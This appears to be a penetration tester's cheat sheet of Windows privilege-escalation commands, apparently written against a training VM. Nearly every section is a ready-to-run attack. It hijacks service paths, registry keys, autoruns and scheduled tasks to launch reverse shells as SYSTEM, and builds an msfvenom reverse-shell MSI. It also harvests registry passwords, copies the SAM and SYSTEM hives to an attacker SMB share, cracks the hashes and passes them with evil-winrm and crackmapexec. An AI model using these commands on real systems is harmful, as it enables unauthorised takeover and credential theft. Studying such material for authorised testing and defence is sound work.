>Insecure service permission

```powershell
#Use accesschk.exe to check the user account's permissions on service
accesschk.exe /accepteula -uwcqv $USER $SERVICE

#Query the service and note that it runs with SYSTEM privileges 
sc qc $SERVICE

#Modify the service config and set the BINARY_PATH_NAME (binpath) to the reverse shell executable you created
sc config $SERVICE binpath= "C:\PATH\To\shell.exe"

#start the service make sure your ncat listener is ready
net start $SERVICE
```

>Unquoted Service Path

```powershell
#checking for services with folder that is not in quote 
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\\" | findstr /i /v """

Get-WmiObject win32_service | select Name,PathName,StartMode,StartName | where {$_.StartMode -ne "Disabled" -and $_.StartName -eq "LocalSystem" -and $_.PathName -notmatch "`"" -and $_.PathName -notmatch "C:\\Windows"} | Format-List

#using powerup 
Get-ServiceUnquoted

#query the service to see the path 
sc qc $SERVICE

#Using accesschk.exe to check the permission 
accesschk.exe /accepteula -uwdq "C:\Program Files\Unquoted Path Service\"

#copy the reverse shell payload exe to the path of the unquoted service 
copy C:\Path\shell.exe "C:\Program Files\Unquoted.exe"

#fire ncat listener and start the service
net start $unquotedsvc
```


>Weak Registry Permissions

```powershell
#using accesschk.exe to check for weak registery key permissions
accesschk.exe /accepteula $USER -kvuqsw hklm\System\CurrentControlSet\services
accesschk64.exe -kw hklm\System\CurrentControlSet\Services | more

#query the registry key found to know the path
sc qc $registryservice

#overwriting the image path registry key to the path of reverse shell payload
reg add HKLM\SYSTEM\CurrentControlSet\services\$REGKEY /v ImagePath /t REG_EXPAND_SZ /d C:\$PATHto\Shell.exe /f 

#fire up ncat listener and start the reg service 
net start $REGSVC
```

> [!note] Using accesschk.exe, note that the registry entry for the regsvc service is writable by the "NT AUTHORITY\INTERACTIVE" group (essentially all logged-on users):


>Insecure Service Executables

```powershell
#using accesschk.exe to check the permissions of a service exec file
accesschk.exe /accepteula -quvw "C:\Program Files\$PATH Service\$EXEC.exe"

#query the service 
sc qc $Service

#Copy the shell.exe executable you created and replace it with the $Service.exe 
copy C:\Shell.exe "C:\Program Files\$PATH Service\filepermservice.exe" /Y

#fire up ncat listener and start the service
net start $Service
```


>Registry - AutoRuns

```powershell
#query the registry key for autorun execs
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

#using accesschk.exe to check for permissions
accesschk.exe /accepteula -wvu "C:\Program Files\Autorun Program\program.exe"

#copy the shell.exe exec created and replace it with the autorun.exe program
copy C:\shell.exe "C:\Program Files\Autorun Program\program.exe" /Y

#fire up ncat listener and restart the rdp session to trgger the shell

```

> [!note] in a real world engagement, you would have to wait for an administrator to log in themselves!


>Registry - AlwaysInstallElevated

```powershell
#first query the registry for AlwaysInstalledelevated keys
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

#next generate a windows installer reverse shell with msfvenom 
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$1337 -f msi -o reverse.msi

#transfer the msi file to the target and run the installer to trigger the shell
msiexec /quiet /qn /i C:\$PATH\shell.msi
```

> [!note] both registry keys for alwaysinstalled elevated are set to 1 (0x1)


>Passwords - Registry

```powershell
#checking reg keys for stored password
reg query HKLM /f password /t REG_SZ /s
reg query HKLU /f password /t REG_SZ /s

#checking admin logon creds
reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\winlogon"

#spawning cmd with the password found on kali 
winexe -U 'admin%$Password' //$IP cmd.exe
```

> [!note] For some reason sometimes the password does not get stored in the registry.


>Passwords - Saved Creds

```powershell
#list any saved credential
cmd /list

#then trigger a reverse shell as a user that is creds are saved fire ncat lister
runas /savecred /user:$USER C:\$PATH\shell.exe
```


>Passwords - Security Account Manager (SAM)

>[!note] The SAM and SYSTEM files can be used to extract user password hashes. This VM has insecurely stored backups of the SAM and SYSTEM files in the C:\Windows\Repair\ directory.

```powershell
# SAM & SYSTEM Usually %SYSTEMROOT% = C:\Windows
C:\Windows\repair\SAM
C:\Windows\System32\config\RegBack\SAM
C:\Windows\System32\config\SAM
C:\Windows\repair\system
C:\Windows\System32\config\SYSTEM
C:\Windows\System32\config\RegBack\system
```
working with it 
```powershell
#first transefer the SAM and SYSTEM files to our machine through SMB
copy C:\Windows\Repair\SAM \\$IP\share\
copy C:\Windows\Repair\SYSTEM \\$IP\share\

#next use credumb github tool
git clone https://github.com/Tib3rius/creddump7

#dump the sam hashes from SAM & SYSTEM file
python3 creddump7/pwdump.py SYSTEM SAM

#crack the hash
hashcat -m 1000 --force $hash /usr/share/wordlists/rockyou.txt
```


 >Passwords - Passing the Hash (**PTH**)

```shell
#PTH with evil-winrm
evil-winrm -i $IP -u $User -H $HASH

#PTH using crackmapexec
crackmapexec smb $IP -u $User -H $Hash
crackmapexec smb $IP -u $User -H $Hash --local-auth

#PTH using impacket-secretdump
impacket-secretsdump $User@$IP -hashes $HASH

#PTH using smbclient 
smbclient //$IP/share -U $User --pw-nt-hash $HASH -W $Domain
```



>Scheduled Tasks

```powershell
#check the content of the scheduled task
type C:\DevTools\CleanUp.ps1

#using accesschk to check permission
.\accesschk.exe /accepteula -quvw user C:\DevTools\CleanUp.ps1

#add our reverse shell payload into the scheduled task script
echo reverseshell >> C:\DevTools\CleanUp.ps1
```


